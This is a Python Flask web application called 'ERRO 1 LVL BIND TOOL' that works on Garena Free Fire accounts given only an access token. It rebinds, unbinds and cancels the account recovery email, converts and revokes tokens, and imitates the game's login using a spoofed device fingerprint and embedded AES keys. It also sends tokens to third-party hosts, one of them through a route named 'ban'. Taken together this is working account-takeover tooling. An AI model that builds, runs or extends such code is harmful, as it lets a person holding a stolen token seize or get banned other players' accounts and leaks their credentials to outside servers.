import os
import sys
import json
import time
import base64
import hashlib
import urllib.parse
import urllib3
import requests
import uuid
from datetime import datetime
from flask import Flask, render_template, request, jsonify
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ---------- Protobuf (optional) ----------
try:
    import MajoRLogin_pb2 as mLpB
    import MajorLoginRes_pb2 as mLrPb
    PB_AVAILABLE = True
except ImportError:
    PB_AVAILABLE = False
    mLpB = None
    mLrPb = None

app = Flask(__name__)
app.secret_key = os.urandom(24)

# ================= CONSTANTS =================
OB_VERSION = "OB56"
CLIENT_VERSION = "1.135.4"
CLIENT_VERSION_CODE = "2019121489"
UNITY_VERSION = "2018.4.12f1"
UNITY_USER_AGENT = f"UnityPlayer/{UNITY_VERSION} (UnityWebRequest/1.0, libcurl/8.5.0-DEV)"
LOGIN_URL = "https://loginbp.ppmainecoonghj.com"

AeSkEy = b'4>!?DMF*4U+:T$.4'
AeSiV = b'tru1*eN!tIC.b}j~'

_OB56_102 = bytes.fromhex(
    "4a521717585a5f0848530e170e58110d173a5d0508545c730914076a1507525b436b5a0162"
)
_OB56_108 = bytes.fromhex(
    "474752450101010074020000a1c032da9739fca9d42675b36ae2d8bb1eb62363db9e9aacf5e31b69bba429f196af2a8d"
    "07fc613241718f7b614109fa3ad737f74ed07d8102719606abe4a08b9535b4edebc820f32a71b5ec6c13691b95ff26dc"
    "3fc04c7b56961743ba398580cc82fe653005f417a05814f4d9a724a4b0c88954c141c765de7ee4833cf72db56cb65b04"
    "1440fbc85cb901eb6a8c391989645e18233d40eb488411d71cda9af027b9746d05a8d4eafa737db9dd4a876eee8ccb5a"
    "7d76ae9ac3c786a2e601bc0ebd50696a34b3b0e0e6ba74b4608cd73b3a513acda9eddc05d23dad74b4840d99e1c7abb7"
    "d880c1519806124ba63aeda42a5658e45b7311d5a7d0e1d1e17c95bb83c9f23c6d5ffa32ef2aa1314084727fff95704f"
    "5194e2f79cd02c5dd5407a31fade65f53246d7f1f2672ebad8ecbd5cef2f55358f20307b80642f2b694bb34bb51a3eeb"
    "f615f9e0dc8157f15adea4fb1187daeaf11141c5f4299bdfebf5da802ffcaa2d2c1dcda0ecba2af2fb95a03a93a60189"
    "508f1d55a3e8759fc12f1589a40be776f941250127a3a4c50cfb3c5272201181c615a479ff73b269f4d0ad427ec9579fe"
    "c714ce46821db1285f3aa6c4ac08c18d209dd1db665c497f24926fb63ffc299236bc12b8b0a8eec7b02fa1bd2a0d163b"
    "52520706a96aeda5b715144ad6f43760ac1b8e64d5513c4eb0a7beb8f1fc45acc92a8f7cee77fee3e3411a94fb81921a"
    "b347a61284d2031899677a0efe11a4fa40a46e53ff3d9e1e333de215eeaab16d8f16885c45f1a11cf28d4fe3d08f58d3"
    "4a0a326bb9bc4374fc5ebf3f8df781630b04d106791397c26a37f891aeb1722b72c3c21789f0753d63d508b2705d62a4b"
    "5671aefae8e902c041dea04bdbf71523a85bbbb3798e162133017d4751665cd1f6f3959dd5d48d7873541b8c0ade5731"
    "e94b8177f6b089"
)

PLATFORM_MAP = {
    1: "Garena", 3: "Facebook", 4: "Guest", 5: "VK",
    6: "Huawei", 7: "Apple", 8: "Google", 10: "GameCenter / Line",
    11: "X (Twitter)", 13: "Apple ID", 28: "Line", 35: "TikTok"
}

# ================= HELPERS =================
def enc(d):
    return AES.new(AeSkEy, AES.MODE_CBC, AeSiV).encrypt(pad(d, 16))

def dec(d):
    return unpad(AES.new(AeSkEy, AES.MODE_CBC, AeSiV).decrypt(d), 16)

def _enc_varint(v):
    out = bytearray()
    while True:
        b = v & 0x7F
        v >>= 7
        if v:
            out.append(b | 0x80)
        else:
            out.append(b)
            break
    return bytes(out)

def _pb_encode_dict(fields):
    out = bytearray()
    for k in sorted(fields.keys()):
        v = fields[k]
        if v is None:
            continue
        if isinstance(v, bool):
            v = int(v)
        if isinstance(v, int):
            out.extend(_enc_varint((k << 3) | 0) + _enc_varint(v))
        elif isinstance(v, bytes):
            out.extend(_enc_varint((k << 3) | 2) + _enc_varint(len(v)) + v)
        else:
            b = str(v).encode("utf-8")
            out.extend(_enc_varint((k << 3) | 2) + _enc_varint(len(b)) + b)
    return bytes(out)

def build_majorlogin(tok, open_id, p_type, region="BD"):
    reg = str(region or "BD").upper()
    plat_str = str(p_type or "4")
    plat_int = int(plat_str) if plat_str.isdigit() else 4
    oid_seed = sum(ord(c) for c in str(open_id or "0"))
    dev_uuid = str(uuid.uuid5(uuid.NAMESPACE_DNS, f"jxe_{open_id}"))
    fields = {
        3: str(datetime.now())[:-7],
        4: "free fire",
        5: 1 if plat_str in ("1", "4") else plat_int,
        7: CLIENT_VERSION,
        8: "Android OS 14 / API-34 (UP1A.231005.007/E135FXXSEEZE2)",
        9: "Handheld",
        10: "airtel",
        11: "CarrierDataNetwork",
        12: 1672,
        13: 750,
        14: "338",
        15: "ARMv7 VFPv3 NEON | 2002 | 8",
        16: 3702,
        17: "Mali-G52",
        18: "OpenGL ES 3.2 v1.r38p1-01bet0-mbs2v41_0.6d20ec041e51b2f2d25dfc265586ebe8",
        19: f"Google|{dev_uuid}",
        20: "103.145.112.210",
        21: "en",
        22: str(open_id),
        23: plat_str,
        24: "Handheld",
        25: "samsung SM-E135F",
        26: reg,
        29: str(tok),
        30: 1,
        41: "airtel",
        42: "Cellular",
        57: "dd9d4c174e0472d34b7fd34bd5924bc9" if reg == "IND" else "7428b253defc164018c604a1ebbfebdf",
        60: 52037, 61: 5355, 62: 3723, 63: 3, 64: 5483, 65: 52037, 66: 5483, 67: 52037,
        73: 3 if reg == "IND" else 1,
        74: "/data/app/~~OlJmIW-Yzl-44x2WnJP4Nw==/com.garena.game.ffi-_eDk_pQQMiFk1YUeqwJBvQ==/lib/arm64" if reg == "IND" else "/data/app/com.dts.freefireth-luEmAzOfnaLrcevaINXDzw==/lib/arm64",
        76: 3 if reg == "IND" else 1,
        77: "dd9d4c174e0472d34b7fd34bd5924bc9|/data/app/~~OlJmIW-Yzl-44x2WnJP4Nw==/com.garena.game.ffi-_eDk_pQQMiFk1YUeqwJBvQ==/base.apk" if reg == "IND" else "2005116b63d621a3d42d55a46afff998|/data/app/com.dts.freefireth-luEmAzOfnaLrcevaINXDzw==/base.apk",
        78: 3, 79: 2, 81: "64", 83: CLIENT_VERSION_CODE,
        86: "OpenGLES2", 87: 8191, 88: plat_int,
        90: "Mumbai" if reg == "IND" else "Khulna",
        91: "A" if reg == "IND" else "D",
        92: 9000 + (oid_seed % 9000),
        93: "android",
        94: "KqsHT3Yeqo3RLRl8efNiL3aL/1SHwlSrtK0DwNAqdkNBQz70TeVy+icaIwuR3UK4b65Uf3IG5xBFEv0uu+jQZI+rOYCmNCsXjJT4QcZaYgoaaUGG",
        95: 111107,
        96: '{"cur_rate":null,"support_etc2":false}',
        97: 1, 98: 1, 99: plat_str, 100: plat_str,
        102: _OB56_102, 103: 1, 104: 53792, 105: 1,
        106: "https://dl-tata.freefireind.in/live/ABHotUpdates/|https://core-tata.freefireind.in/live/ABHotUpdates/|dff941d41e6e3a9e76f05ed71fdc8d87" if reg == "IND" else "https://dl-bs.ggpolarbear.com/live/ABHotUpdates/|https://core-bs.ggpolarbear.com/live/ABHotUpdates/|6a424c8e961f5b2ca2bb70259b5a2685",
        107: "1.763c4ba554933976" if reg == "IND" else "1.ca0297f5195a4bdf",
        108: _OB56_108,
    }
    return enc(_pb_encode_dict(fields))

def _decode_jwt_meta(jwt_token):
    try:
        payload_b64 = jwt_token.split('.')[1]
        payload_b64 += "=" * ((4 - len(payload_b64) % 4) % 4)
        decoded = json.loads(base64.urlsafe_b64decode(payload_b64).decode('utf-8'))
        p_id = decoded.get("external_type", 0)
        return {
            "name": urllib.parse.unquote(str(decoded.get("nickname", "Unknown"))),
            "uid": decoded.get("account_id", "Unknown"),
            "region": str(decoded.get("lock_region", "BD") or "BD").upper(),
            "platform": PLATFORM_MAP.get(p_id, f"Unknown ({p_id})"),
        }
    except Exception:
        return {}

def _resolve_open_id(token):
    oId, p_hint = None, None
    try:
        r = requests.get(
            f"https://100067.connect.garena.com/oauth/token/inspect?token={token}",
            headers={"User-Agent": "Mozilla/5.0"},
            timeout=6,
        ).json()
        oId = r.get("open_id")
        p_hint = r.get("platform")
    except Exception:
        pass
    if not oId:
        try:
            uid_headers = {"access-token": token, "user-agent": "Mozilla/5.0"}
            uid_res = requests.get(
                "https://prod-api.reward.ff.garena.com/redemption/api/auth/inspect_token/",
                headers=uid_headers,
                verify=False,
                timeout=6,
            ).json()
            uid = uid_res.get("uid")
            if uid:
                openid_res = requests.post(
                    "https://topup.pk/api/auth/player_id_login",
                    json={"app_id": 100067, "login_id": str(uid)},
                    verify=False,
                    timeout=6,
                ).json()
                oId = openid_res.get("open_id")
        except Exception:
            pass
    return oId, p_hint

def _parse_majorlogin_bytes(content):
    if not PB_AVAILABLE:
        return None
    for off in [0, 64] + list(range(min(128, len(content)))):
        if off >= len(content):
            break
        try:
            res = mLrPb.MajorLoginRes()
            res.ParseFromString(content[off:])
            if res.token and "." in res.token:
                return res
        except Exception:
            continue
    return None

def _major_login_ob56(access_token, open_id, platform=None, region="BD"):
    platforms = [int(platform)] if platform and str(platform).isdigit() else [4, 8, 3, 6]
    last_err = ""
    for p_type in platforms:
        pl = build_majorlogin(access_token, open_id, p_type, region=region)
        headers = {
            "Host": "loginbp.ppmainecoonghj.com",
            "User-Agent": UNITY_USER_AGENT,
            "Accept": "*/*",
            "Accept-Encoding": "deflate, gzip",
            "Content-Type": "application/x-www-form-urlencoded",
            "X-GA": "v1 1",
            "X-GA-SV": str(int(time.time())),
            "X-Unity-Version": UNITY_VERSION,
            "ReleaseVersion": OB_VERSION,
        }
        try:
            x = requests.post(f"{LOGIN_URL}/MajorLogin", headers=headers, data=pl, timeout=12, verify=False)
            if x.status_code == 200:
                res = _parse_majorlogin_bytes(x.content)
                if not res:
                    try:
                        res = _parse_majorlogin_bytes(dec(x.content))
                    except Exception:
                        pass
                if res and res.token:
                    srv = (res.server_url or "").strip()
                    if srv and not srv.startswith(("http://", "https://")):
                        srv = "https://" + srv
                    return {
                        "jwt": res.token,
                        "platform": p_type,
                        "region": (res.lock_region or res.noti_region or region or "BD").upper(),
                        "server_url": srv.rstrip("/"),
                    }, None
                last_err = "JWT missing in MajorLogin response"
            else:
                last_err = f"HTTP {x.status_code}: {x.text[:100]}"
        except Exception as e:
            last_err = str(e)
    return None, last_err or "MajorLogin failed across all platforms"

def _client_url_for_region(region, server_url=""):
    r = str(region or "BD").upper()
    s = str(server_url or "").strip().rstrip("/")
    if r == "IND":
        if not s or "ppmainecoonghj.com" in s:
            return "https://clientbp.freefireind.in"
    if r in ("BR", "US", "NA", "SAC"):
        if not s or "ppmainecoonghj.com" in s:
            return "https://client.us.freefiremobile.com"
    return s or "https://clientbp.ppmainecoonghj.com"

def read_varint(data, offset):
    res = 0
    shift = 0
    while True:
        if offset >= len(data):
            break
        b = data[offset]
        offset += 1
        res |= (b & 0x7f) << shift
        if not (b & 0x80):
            break
        shift += 7
    return res, offset

def parse_record(data):
    rec = {}
    offset = 0
    while offset < len(data):
        tag, offset = read_varint(data, offset)
        wt, f = tag & 7, tag >> 3
        if wt == 0:
            val, offset = read_varint(data, offset)
            if f == 1:
                rec['ts'] = val
            elif f == 2:
                rec['ram'] = val
        elif wt == 2:
            length, offset = read_varint(data, offset)
            val = data[offset:offset + length]
            offset += length
            if f == 3:
                rec['dev'] = val.decode(errors='ignore')
            elif f == 4:
                rec['arch'] = val.decode(errors='ignore')
        else:
            break
    return rec

def parse_history_protobuf(data):
    records = []
    offset = 0
    while offset < len(data):
        tag, offset = read_varint(data, offset)
        wt, f = tag & 7, tag >> 3
        if wt == 0:
            val, offset = read_varint(data, offset)
        elif wt == 2:
            length, offset = read_varint(data, offset)
            val = data[offset:offset + length]
            offset += length
            if f == 1:
                records.append(parse_record(val))
        else:
            break
    return records

def convert_seconds(s):
    d, h = divmod(s, 86400)
    h, m = divmod(h, 3600)
    m, s = divmod(m, 60)
    return f"{d}d {h}h {m}m {s}s"

# ================= API ROUTES =================
@app.route("/")
def index():
    return render_template("index.html")

@app.route("/api/bind-info", methods=["POST"])
def api_bind_info():
    data = request.json or {}
    token = data.get("access_token", "").strip()
    if not token:
        return jsonify({"ok": False, "error": "Access token required"})

    out = {"ok": True, "player": {}, "bind": {}}

    try:
        player_url = f"https://api-otrss.garena.com/support/callback/?access_token={token}"
        p_res = requests.get(
            player_url,
            headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"},
            timeout=15,
            allow_redirects=True,
        )
        parsed = urllib.parse.urlparse(p_res.url)
        q = urllib.parse.parse_qs(parsed.query)
        out["player"] = {
            "uid": q.get("account_id", ["Unknown"])[0],
            "nickname": q.get("nickname", ["Unknown"])[0],
            "region": q.get("region", ["Unknown"])[0],
        }
    except Exception as e:
        out["player"] = {"error": str(e)}

    try:
        url = "https://100067.connect.garena.com/game/account_security/bind:get_bind_info"
        r = requests.get(
            url,
            params={"app_id": "100067", "access_token": token},
            headers={
                "User-Agent": "GarenaMSDK/4.0.19P9(Redmi Note 5 ;Android 9;en;US;)",
                "Connection": "Keep-Alive",
                "Accept-Encoding": "gzip",
            },
            timeout=15,
        )
        if r.status_code == 200:
            d = r.json()
            out["bind"] = {
                "email": d.get("email", ""),
                "email_to_be": d.get("email_to_be", ""),
                "countdown": convert_seconds(d.get("request_exec_countdown", 0)),
                "result": d.get("result", -1),
            }
        else:
            out["bind"] = {"error": f"HTTP {r.status_code}"}
    except Exception as e:
        out["bind"] = {"error": str(e)}

    return jsonify(out)

@app.route("/api/bind-email", methods=["POST"])
def api_bind_email():
    data = request.json or {}
    token = data.get("access_token", "").strip()
    email = data.get("email", "").strip()
    otp = data.get("otp", "").strip()
    security_code = data.get("security_code", "").strip()
    stage = data.get("stage", "send")

    headers = {
        "User-Agent": "GarenaMSDK/4.0.30",
        "Content-Type": "application/x-www-form-urlencoded",
        "Accept": "application/json",
    }

    try:
        if stage == "send":
            r = requests.post(
                "https://100067.connect.garena.com/game/account_security/bind:send_otp",
                headers=headers,
                data={
                    "email": email,
                    "locale": "en_PK",
                    "region": "PK",
                    "app_id": "100067",
                    "access_token": token,
                },
                timeout=15,
            )
            return jsonify({"ok": True, "response": r.text})

        if stage == "verify":
            r = requests.post(
                "https://100067.connect.garena.com/game/account_security/bind:verify_otp",
                headers=headers,
                data={
                    "app_id": "100067",
                    "access_token": token,
                    "email": email,
                    "code": otp,
                    "otp": otp,
                    "type": "1",
                },
                timeout=15,
            )
            try:
                verifier = r.json().get("verifier_token", "")
            except Exception:
                verifier = ""
            return jsonify({"ok": True, "response": r.text, "verifier_token": verifier})

        if stage == "create":
            verifier = data.get("verifier_token", "")
            r = requests.post(
                "https://100067.connect.garena.com/game/account_security/bind:create_bind_request",
                headers=headers,
                data={
                    "email": email,
                    "app_id": "100067",
                    "access_token": token,
                    "verifier_token": verifier,
                    "secondary_password": security_code,
                },
                timeout=15,
            )
            return jsonify({"ok": True, "response": r.text})

        return jsonify({"ok": False, "error": "Invalid stage"})
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)})

@app.route("/api/change-bind", methods=["POST"])
def api_change_bind():
    data = request.json or {}
    token = data.get("access_token", "").strip()
    method = data.get("method", "1")
    old_email = data.get("old_email", "").strip()
    new_email = data.get("new_email", "").strip()
    otp = data.get("otp", "").strip()
    sec_code = data.get("security_code", "").strip()
    stage = data.get("stage", "send_old")

    headers = {
        "User-Agent": "GarenaMSDK/4.0.30",
        "Content-Type": "application/x-www-form-urlencoded",
        "Accept": "application/json",
    }

    try:
        if stage == "send_old":
            r = requests.post(
                "https://100067.connect.garena.com/game/account_security/bind:send_otp",
                headers=headers,
                data={
                    "email": old_email,
                    "locale": "en_PK",
                    "region": "PK",
                    "app_id": "100067",
                    "access_token": token,
                },
                timeout=15,
            )
            return jsonify({"ok": True, "response": r.text})

        if stage == "verify_identity":
            if method == "1":
                payload = {
                    "email": old_email,
                    "app_id": "100067",
                    "access_token": token,
                    "otp": otp,
                }
            else:
                hashed = hashlib.sha256(sec_code.encode("utf-8")).hexdigest()
                payload = {
                    "email": old_email,
                    "app_id": "100067",
                    "access_token": token,
                    "secondary_password": hashed,
                }
            r = requests.post(
                "https://100067.connect.garena.com/game/account_security/bind:verify_identity",
                headers=headers,
                data=payload,
                timeout=15,
            )
            try:
                it = r.json().get("identity_token", "")
            except Exception:
                it = ""
            return jsonify({"ok": True, "response": r.text, "identity_token": it})

        if stage == "send_new":
            r = requests.post(
                "https://100067.connect.garena.com/game/account_security/bind:send_otp",
                headers=headers,
                data={
                    "email": new_email,
                    "locale": "en_PK",
                    "region": "PK",
                    "app_id": "100067",
                    "access_token": token,
                },
                timeout=15,
            )
            return jsonify({"ok": True, "response": r.text})

        if stage == "verify_new":
            r = requests.post(
                "https://100067.connect.garena.com/game/account_security/bind:verify_otp",
                headers=headers,
                data={
                    "email": new_email,
                    "app_id": "100067",
                    "access_token": token,
                    "otp": otp,
                },
                timeout=15,
            )
            try:
                vt = r.json().get("verifier_token", "")
            except Exception:
                vt = ""
            return jsonify({"ok": True, "response": r.text, "verifier_token": vt})

        if stage == "rebind":
            r = requests.post(
                "https://100067.connect.garena.com/game/account_security/bind:create_rebind_request",
                headers=headers,
                data={
                    "identity_token": data.get("identity_token", ""),
                    "email": new_email,
                    "app_id": "100067",
                    "verifier_token": data.get("verifier_token", ""),
                    "access_token": token,
                },
                timeout=15,
            )
            return jsonify({"ok": True, "response": r.text})

        return jsonify({"ok": False, "error": "Invalid stage"})
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)})

@app.route("/api/unbind", methods=["POST"])
def api_unbind():
    data = request.json or {}
    token = data.get("access_token", "").strip()
    method = data.get("method", "1")
    email = data.get("email", "").strip()
    otp = data.get("otp", "").strip()
    sec_code = data.get("security_code", "").strip()
    stage = data.get("stage", "send")

    headers = {
        "User-Agent": "GarenaMSDK/4.0.30",
        "Content-Type": "application/x-www-form-urlencoded",
        "Accept": "application/json",
    }

    try:
        if stage == "send":
            r = requests.post(
                "https://100067.connect.garena.com/game/account_security/bind:send_otp",
                headers=headers,
                data={
                    "email": email,
                    "locale": "en_PK",
                    "region": "PK",
                    "app_id": "100067",
                    "access_token": token,
                },
                timeout=15,
            )
            return jsonify({"ok": True, "response": r.text})

        if stage == "verify_identity":
            if method == "1":
                payload = {
                    "email": email,
                    "app_id": "100067",
                    "access_token": token,
                    "otp": otp,
                }
            else:
                hashed = hashlib.sha256(sec_code.encode("utf-8")).hexdigest()
                payload = {
                    "email": email,
                    "app_id": "100067",
                    "access_token": token,
                    "secondary_password": hashed,
                }
            r = requests.post(
                "https://100067.connect.garena.com/game/account_security/bind:verify_identity",
                headers=headers,
                data=payload,
                timeout=15,
            )
            try:
                it = r.json().get("identity_token", "")
            except Exception:
                it = ""
            return jsonify({"ok": True, "response": r.text, "identity_token": it})

        if stage == "unbind":
            r = requests.post(
                "https://100067.connect.garena.com/game/account_security/bind:create_unbind_request",
                headers=headers,
                data={
                    "app_id": "100067",
                    "access_token": token,
                    "identity_token": data.get("identity_token", ""),
                },
                timeout=15,
            )
            return jsonify({"ok": True, "response": r.text})

        return jsonify({"ok": False, "error": "Invalid stage"})
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)})

@app.route("/api/cancel-bind", methods=["POST"])
def api_cancel_bind():
    data = request.json or {}
    token = data.get("access_token", "").strip()
    headers = {
        "User-Agent": "GarenaMSDK/4.0.30",
        "Content-Type": "application/x-www-form-urlencoded",
        "Accept": "application/json",
    }
    try:
        r = requests.post(
            "https://100067.connect.garena.com/game/account_security/bind:cancel_request",
            headers=headers,
            data={"app_id": "100067", "access_token": token},
            timeout=15,
        )
        return jsonify({"ok": True, "response": r.text})
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)})

@app.route("/api/eat-to-token", methods=["POST"])
def api_eat_to_token():
    data = request.json or {}
    user_input = data.get("eat", "").strip()
    eat_token = None
    if "http" in user_input or "?" in user_input:
        parsed = urllib.parse.urlparse(user_input)
        q = urllib.parse.parse_qs(parsed.query)
        if "eat" in q:
            eat_token = q["eat"][0]
    else:
        eat_token = user_input
    if not eat_token:
        return jsonify({"ok": False, "error": "Could not find EAT token in input"})
    try:
        r = requests.get(
            f"https://api-otrss.garena.com/support/callback/?access_token={eat_token}",
            headers={"User-Agent": "Mozilla/5.0 (Linux; Android 13; Mobile) AppleWebKit/537.36"},
            allow_redirects=True,
            timeout=15,
        )
        parsed = urllib.parse.urlparse(r.url)
        q = urllib.parse.parse_qs(parsed.query)
        if "access_token" in q:
            return jsonify({
                "ok": True,
                "access_token": q["access_token"][0],
                "nickname": urllib.parse.unquote(q.get("nickname", ["Unknown"])[0]),
                "account_id": q.get("account_id", ["Unknown"])[0],
                "region": q.get("region", ["Unknown"])[0],
            })
        return jsonify({"ok": False, "error": "Access token not found in redirect"})
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)})

@app.route("/api/revoke-token", methods=["POST"])
def api_revoke_token():
    data = request.json or {}
    token = data.get("access_token", "").strip()
    if not token:
        return jsonify({"ok": False, "error": "Token required"})
    try:
        res = requests.get(
            f"https://api-otrss.garena.com/support/callback/?access_token={token}",
            headers={"User-Agent": "Mozilla/5.0"},
            allow_redirects=True,
            timeout=15,
        )
        parsed = urllib.parse.urlparse(res.url)
        q = urllib.parse.parse_qs(parsed.query)
        if "access_token" not in q:
            return jsonify({"ok": False, "error": "Token already invalid or expired"})
        nickname = urllib.parse.unquote(q.get("nickname", ["Unknown"])[0])
        account_id = q.get("account_id", ["Unknown"])[0]
        region = q.get("region", ["Unknown"])[0]

        refresh_token = "1380dcb63ab3a077dc05bdf0b25ba4497c403a5b4eae96d7203010eafa6c83a8"
        logout_url = f"https://100067.connect.garena.com/oauth/logout?access_token={token}&refresh_token={refresh_token}"
        lr = requests.get(logout_url, headers={"User-Agent": "Mozilla/5.0"}, timeout=15)
        if lr.status_code == 200 and "error" not in lr.text:
            return jsonify({
                "ok": True,
                "nickname": nickname,
                "account_id": account_id,
                "region": region,
                "status": "Revoked",
            })
        return jsonify({"ok": False, "error": f"Logout failed: HTTP {lr.status_code}"})
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)})

@app.route("/api/access-to-jwt", methods=["POST"])
def api_access_to_jwt():
    data = request.json or {}
    token = data.get("access_token", "").strip()
    if not token:
        return jsonify({"ok": False, "error": "Token required"})

    oId, p_hint = _resolve_open_id(token)
    if oId:
        ml, err = _major_login_ob56(token, oId, platform=p_hint)
        if ml and ml.get("jwt"):
            meta = _decode_jwt_meta(ml["jwt"])
            return jsonify({"ok": True, "jwt": ml["jwt"], "meta": meta, "platform": ml.get("platform")})
        return jsonify({"ok": False, "error": f"MajorLogin failed: {err}"})

    try:
        r = requests.get(
            f"https://acesstojwt-sigma.vercel.app/token?access_token={token}",
            headers={"User-Agent": "Mozilla/5.0"},
            timeout=15,
        )
        if r.status_code == 200:
            raw = r.text.strip()
            try:
                j = json.loads(raw)
                jwt = j.get("token", raw) if isinstance(j, dict) else raw
            except Exception:
                jwt = raw
            return jsonify({"ok": True, "jwt": jwt, "meta": _decode_jwt_meta(jwt) if "." in jwt else {}})
        return jsonify({"ok": False, "error": f"HTTP {r.status_code}"})
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)})

@app.route("/api/login-history", methods=["POST"])
def api_login_history():
    data = request.json or {}
    token = data.get("token", "").strip()
    if not token:
        return jsonify({"ok": False, "error": "Token required"})

    jwt_token = None
    srv_url = ""

    if token.startswith("ey") and "." in token:
        jwt_token = token
    else:
        oId, p_hint = _resolve_open_id(token)
        if not oId:
            return jsonify({"ok": False, "error": "Failed to extract Open ID"})
        ml, err = _major_login_ob56(token, oId, platform=p_hint)
        if not ml or not ml.get("jwt"):
            return jsonify({"ok": False, "error": f"MajorLogin failed: {err}"})
        jwt_token = ml["jwt"]
        srv_url = ml.get("server_url", "")

    meta = _decode_jwt_meta(jwt_token)
    region = meta.get("region", "BD")
    base_url = _client_url_for_region(region, srv_url)
    host = urllib.parse.urlparse(base_url).hostname or "clientbp.ppmainecoonghj.com"

    hH = {
        "Authorization": f"Bearer {jwt_token}",
        "X-Unity-Version": UNITY_VERSION,
        "X-GA": "v1 1",
        "X-GA-SV": str(int(time.time())),
        "ReleaseVersion": OB_VERSION,
        "Content-Type": "application/x-www-form-urlencoded",
        "User-Agent": UNITY_USER_AGENT,
        "Accept": "*/*",
        "Accept-Encoding": "deflate, gzip",
        "Host": host,
        "Connection": "Keep-Alive",
    }

    try:
        r = requests.post(f"{base_url}/GetLoginHistory", headers=hH, data=enc(b""), timeout=15, verify=False)
        if r.status_code != 200:
            return jsonify({"ok": False, "error": f"HTTP {r.status_code}"})
        try:
            d = dec(r.content)
        except Exception:
            d = r.content
        records = parse_history_protobuf(d)
        formatted = []
        for rec in records:
            ts = rec.get("ts", 0)
            try:
                dt = datetime.fromtimestamp(ts).strftime("%Y-%m-%d %H:%M:%S")
            except Exception:
                dt = "Invalid"
            formatted.append({
                "timestamp": ts,
                "date": dt,
                "device": rec.get("dev", "Unknown"),
                "arch": rec.get("arch", "Unknown"),
                "ram": rec.get("ram", 0),
            })
        return jsonify({"ok": True, "meta": meta, "records": formatted, "host": host})
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)})

@app.route("/api/platform-binds", methods=["POST"])
def api_platform_binds():
    data = request.json or {}
    token = data.get("access_token", "").strip()
    if not token:
        return jsonify({"ok": False, "error": "Token required"})
    try:
        r = requests.get(
            "https://100067.connect.garena.com/bind/app/platform/info/get",
            params={"access_token": token},
            headers={
                "User-Agent": "GarenaMSDK/4.0.19P9(Redmi Note 5 ;Android 9;en;US;)",
                "Connection": "Keep-Alive",
                "Accept-Encoding": "gzip",
            },
            timeout=10,
        )
        if r.status_code != 200:
            return jsonify({"ok": False, "error": f"HTTP {r.status_code}"})
        d = r.json()
        bounded = d.get("bounded_accounts", [])
        available = d.get("available_platforms", [])
        return jsonify({
            "ok": True,
            "bounded": [{"id": p, "name": PLATFORM_MAP.get(p, f"Unknown ({p})")} for p in bounded],
            "available": [{"id": p, "name": PLATFORM_MAP.get(p, f"Unknown ({p})")} for p in available],
        })
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)})

@app.route("/api/ban", methods=["POST"])
def api_ban():
    data = request.json or {}
    token = data.get("access_token", "").strip()
    if not token:
        return jsonify({"ok": False, "error": "Token required"})
    try:
        r = requests.get(
            f"https://toji-api-jwt.vercel.app/ban?token={token}",
            headers={"User-Agent": "Mozilla/5.0"},
            timeout=20,
        )
        return jsonify({"ok": True, "status_code": r.status_code, "response": r.text})
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)})

@app.route("/api/owner")
def api_owner():
    return jsonify({
        "developer": "@mahir",
        "telegram": "@mahir",
        "channel": "https://t.me/mahir",
        "version": "V3.0 (Premium / Secure)",
        "tool": "ERRO 1 LVL BIND TOOL",
    })

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    print(f"\n🚀 ERRO 1 LVL BIND TOOL running → http://127.0.0.1:{port}\n")
    app.run(host="0.0.0.0", port=port, debug=False)